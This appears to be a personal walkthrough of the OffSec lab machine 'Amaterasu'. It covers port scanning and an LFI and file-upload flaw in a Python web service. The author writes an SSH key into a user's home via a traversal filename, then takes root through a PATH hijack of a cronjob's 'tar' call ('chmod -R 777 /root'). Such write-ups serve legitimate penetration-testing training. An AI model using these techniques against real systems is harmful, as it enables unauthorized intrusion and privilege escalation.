# Amaterasu

*lab link:* https://portal.offsec.com/machine/amaterasu-49068/overview/details

---

### Port enumeration

rustscan:

```bash
rustscan -a 192.168.228.249 -g -- -Pn 
192.168.228.249 -> [21,25022,33414,40080]
```

nmap TCP:

```bash
sudo nmap -sTCV -Pn -open -T4 192.168.228.249 -p 21,25022,33414,40080                    
[sudo] password for kali: 
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-27 18:36 -0500
Nmap scan report for 192.168.228.249
Host is up (0.017s latency).

PORT      STATE SERVICE VERSION
21/tcp    open  ftp     vsftpd 3.0.3
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to 192.168.45.228
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 2
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: TIMEOUT
25022/tcp open  ssh     OpenSSH 8.6 (protocol 2.0)
| ssh-hostkey: 
|   256 68:c6:05:e8:dc:f2:9a:2a:78:9b:ee:a1:ae:f6:38:1a (ECDSA)
|_  256 e9:89:cc:c2:17:14:f3:bc:62:21:06:4a:5e:71:80:ce (ED25519)
33414/tcp open  http    Werkzeug httpd 2.2.3 (Python 3.9.13)
|_http-server-header: Werkzeug/2.2.3 Python/3.9.13
|_http-title: 404 Not Found
40080/tcp open  http    Apache httpd 2.4.53 ((Fedora))
|_http-title: My test page
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Apache/2.4.53 (Fedora)
Service Info: OS: Unix
```

nmap UDP:

```bash
sudo nmap -sU --top-port=60 --reason -open -T4 -Pn 192.168.228.249                       
[sudo] password for kali: 
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-27 18:36 -0500
Nmap scan report for 192.168.228.249
Host is up, received user-set.
All 60 scanned ports on 192.168.228.249 are in ignored states.
Not shown: 60 open|filtered udp ports (no-response)

Nmap done: 1 IP address (1 host up) scanned in 7.69 seconds

```

*note:*
* FTP port open with possible "Anonymous" login
* SSH on port 25033
* Python server on port 33414
* Apache server on port 40080

### FTP

the login is successful but nothing seems to be available.

![[Pasted image 20261227184944.png]]

### SSH service

SSH service uses password for authentication.
If version from banner is correct, this service may be affected by CVE-2024-6387. Will verify this later if no other vector is found.

![[Pasted image 20261227185157.png]]

### Python server

##### Path enumeration

Using `feroxbuster` to enumerate possible paths.

```bash
feroxbuster --url http://192.168.228.249:33414 -w ~/tools/wordlist/big2_Gh0s1h.txt -A -C 404 
```

accessing "/help" path we found out more possible way to interact to the server using the "/file-list" path and the "/file-upload". 

![[Pasted image 20261227185936.png]]

![[Pasted image 20261227191233.png]]


##### LFI

We found that the service if vulnerable to LFI since we can enumerate different location on it.

![[Pasted image 20261227190406.png]]

We are even to list SSH keys of a user but not executing them. 
![[Pasted image 20261227191115.png]]

##### File upload

We can upload a file upload using "/file-upload" and a POST request.

![[Pasted image 20261227192132.png]]

creating a random file to test it and uploading it is a success

![[Pasted image 20261227194626.png]]

We can verify it by accessing "/file-list" path. The file did land in "/tmp" direcectory on the server.
![[Pasted image 20261227194702.png]]

But we can' execute it

after many tries ww can wright into alfredo's ".ssh" directory by adding the full path to the file name

```bash
curl -x http://localhost:8082 -X POST http://192.168.217.249:33414/file-upload -F "filename=/home/alfredo/test.txt" -F "file=@test.txt"
```

![[Pasted image 20261229200620.png]]

We can confirm it by listing the files.

![[Pasted image 20261229200445.png]]

so lets upload "authorized_host" file containing my machine public key


![[Pasted image 20261229200918.png]]

But we hit a file type restriction.

No worries, just renaming the file by adding a text extansing to it but removing it from the "filename" in the POST request.

![[Pasted image 20261229201248.png]]

Then we try to connect using SSH service. And we are in!

![[Pasted image 20261229201611.png]]

### Machine enumeration

Bash history file didn't contain any useful information.

![[Pasted image 20261229203319.png]]

Looking at processes, we can see that they is some active cronjobs.

![[Pasted image 20261229202217.png]]

By enumarating cronjobs, we find this script that run by "root" every minute.

![[Pasted image 20261229204403.png]] ![[Pasted image 20261229204307.png]]

We can cat the script since we can the permission.

![[Pasted image 20261229204937.png]]

Since tar is called without the full path, and the job is executed in "restapi" directory, we can abuse it by a path hijacking techinque: creating a script at the same exact place and name it tar.  

## PrivEsc

In order the be abaile to see the root flag and using an easly cleanable exploit, I will try to open "/root" directory to every one.
So firstly we create script that will do the execute the expected behavior, we name it "tar" and we should be in "restapi" directory.
```bash
echo -e '#!/bin/bash\nchmod -R 777 /root'>tar;chmod +x tar
```

![[Pasted image 20261229221031.png]]

In less than a minute, we can see the root flag.

![[Pasted image 20261231143439.png]]

---
Happy Hunting!